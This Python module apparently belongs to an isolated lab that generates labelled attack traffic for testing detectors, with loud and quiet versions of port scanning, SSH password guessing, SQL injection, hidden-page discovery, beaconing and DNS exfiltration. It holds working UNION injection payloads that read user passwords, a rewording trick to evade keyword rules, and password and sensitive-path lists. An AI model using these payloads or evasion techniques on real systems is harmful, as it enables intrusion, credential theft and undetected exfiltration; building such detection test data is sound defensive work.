"""The six attacks, each with a loud and a quiet version.

Every attack can only reach the lab's own servers, through traffic/wire.py, and
the runner checks the lab is isolated before any of this starts. The beacon and
the DNS exfiltration are harmless: they send dummy bytes, not real data or
malware.

Each attack returns a dict of extra facts for the label, such as how many
requests it made. The ATT&CK technique ids are from Enterprise v20.2.

LOUD means easy to see: fast and in volume. QUIET means slow and small, to see
whether a detector still catches it.
"""

import base64
import string
from urllib.parse import quote

from traffic import wire

LOUD, QUIET = "loud", "quiet"
VERSIONS = (LOUD, QUIET)

# Fake passwords for the SSH guessing. The real one, "sunshine1", is not here,
# so the guessing fails; a lucky hit would only echo a line anyway.
PASSWORD_LIST = [
    "123456", "password", "admin", "letmein", "qwerty", "welcome", "root",
    "toor", "changeme", "student", "login", "password1", "12345678", "iloveyou",
    "monkey", "dragon", "sunshine", "princess", "football", "shadow",
]  # fmt: skip

# Paths a page-discovery tool would try. Only a few exist on the target.
WORDLIST = [
    "admin", "login", "backup", "config", ".git/config", "robots.txt", "db.sql",
    "wp-admin", "phpmyadmin", "server-status", "api", "test", "old", "dev",
    ".env", "console", "status", "debug", "uploads", "hidden", "private",
    "secret", "data", "files/passwords.txt", "cgi-bin", "install", "setup",
]  # fmt: skip

# UNION-based SQL injection payloads for the shop's search page.
PLAIN_INJECTION = [
    "x' UNION SELECT username, password FROM users -- ",
    "x' UNION SELECT name, price FROM products -- ",
    "x' OR '1'='1",
    "x' UNION SELECT sql, name FROM sqlite_master -- ",
]


def _reworded(payload):
    """Reword a payload so it still runs but avoids the plain keywords.

    SQLite keywords ignore case, and /**/ counts as whitespace, so this reads the
    same data as the plain payload while a rule that greps for "UNION SELECT"
    no longer matches. The result is still plain text: the single quote() in
    sql_injection does the one round of URL-encoding the server expects.
    """
    return payload.replace("UNION SELECT", "UniOn/**/SeLeCt").replace(" -- ", "-- ")


def port_scan(targets, rng, version):
    """T1046 Network Service Discovery. Look for open ports on the target."""
    if version == LOUD:
        ports, gap = rng.sample(range(1, 1025), 300), 0.0
    else:
        ports, gap = rng.sample(range(1, 1025), 15), rng.uniform(20, 45)
    open_ports = []
    for port in ports:
        if wire.port_is_open(targets.web_ip, port):
            open_ports.append(port)
        if gap:
            wire.sleep(gap)
    return {
        "dest_port_count": len(ports),
        "open_ports": sorted(open_ports),
        "dest_ports": [22, 80],
    }


def ssh_guess(targets, rng, version):
    """T1110.001 Password Guessing. Try fake passwords on the SSH account."""
    if version == LOUD:
        count, gap = 18, 0.0
    else:
        count, gap = 6, rng.uniform(30, 60)
    passwords = rng.sample(PASSWORD_LIST, count)
    refused = 0
    for password in passwords:
        if wire.ssh_login_fails(targets.web_ip, "student", password):
            refused += 1
        if gap:
            wire.sleep(gap)
    return {"attempts": len(passwords), "refused": refused, "dest_ports": [22]}


def sql_injection(targets, rng, version):
    """T1190 Exploit Public-Facing Application. Read data through the search box."""
    payloads = list(PLAIN_INJECTION)
    rng.shuffle(payloads)
    gap = 0.0 if version == LOUD else rng.uniform(15, 40)
    answered = 0
    for payload in payloads:
        text = payload if version == LOUD else _reworded(payload)
        status, _ = wire.http_request(
            targets.web_ip, targets.web_name, f"/search?q={quote(text, safe='')}"
        )
        # The server answers 200 whether or not a payload reads extra rows. We
        # cannot tell from here which ones leaked without knowing the secret, so
        # we only record that the request was sent and answered. The test checks
        # that the payloads really read data.
        answered += status == 200
        if gap:
            wire.sleep(gap)
    return {"requests": len(payloads), "style": version, "answered": answered, "dest_ports": [80]}


def page_discovery(targets, rng, version):
    """T1595.003 Wordlist Scanning. Guess hidden pages from a word list."""
    if version == LOUD:
        words, gap = WORDLIST, 0.0
    else:
        words, gap = rng.sample(WORDLIST, 6), rng.uniform(20, 45)
    found, missing = 0, 0
    for word in words:
        status, _ = wire.http_request(targets.web_ip, targets.web_name, f"/{word}")
        found += status == 200
        missing += status == 404
        if gap:
            wire.sleep(gap)
    return {"paths_tried": len(words), "found": found, "missing": missing, "dest_ports": [80]}


def web_beacon(targets, rng, version):
    """T1071.001 Web Protocols. Check in with the collector on a schedule.

    Harmless: each check-in posts a few random bytes, not real data.
    """
    if version == LOUD:
        beats, base, jitter = 12, 20.0, 0.0
    else:
        beats, base, jitter = 8, 30.0, 0.5  # up to half the interval, each way
    for _ in range(beats):
        payload = base64.b64encode(rng.randbytes(16)).decode()
        wire.http_request(
            targets.collector_ip, targets.collector_name, "/beacon", "POST", f"d={payload}"
        )
        wire.sleep(base + rng.uniform(-jitter, jitter) * base)
    return {"beacons": beats, "interval_seconds": base, "jittered": jitter > 0, "dest_ports": [80]}


def dns_exfil(targets, rng, version, vary_length=False):
    """T1048.003 Exfiltration Over Unencrypted Non-C2 Protocol (T1071.004 DNS related).

    Harmless: the "data" is random letters inside DNS names sent to the collector.
    Set vary_length=True in quiet mode to avoid fixed 8-character labels.
    """
    if version == LOUD:
        queries, label_length, gap = 30, 40, 0.0
    else:
        queries, label_length, gap = 6, 8, rng.uniform(10, 25)
    alphabet = string.ascii_lowercase + string.digits
    lengths = []
    for _ in range(queries):
        size = rng.randint(6, 24) if (vary_length and version != LOUD) else label_length
        lengths.append(size)
        label = "".join(rng.choice(alphabet) for _ in range(size))
        wire.dns_query(targets.dns_ip, f"{label}.{targets.exfil_domain}")
        if gap:
            wire.sleep(gap)
    return {
        "queries": queries,
        "label_length": lengths if vary_length else label_length,
        "dest_ports": [53],
    }


ATTACKS = {
    "port-scan": (port_scan, "T1046"),
    "ssh-guess": (ssh_guess, "T1110.001"),
    "sql-injection": (sql_injection, "T1190"),
    "page-discovery": (page_discovery, "T1595.003"),
    "web-beacon": (web_beacon, "T1071.001"),
    "dns-exfil": (dns_exfil, "T1048.003"),
}
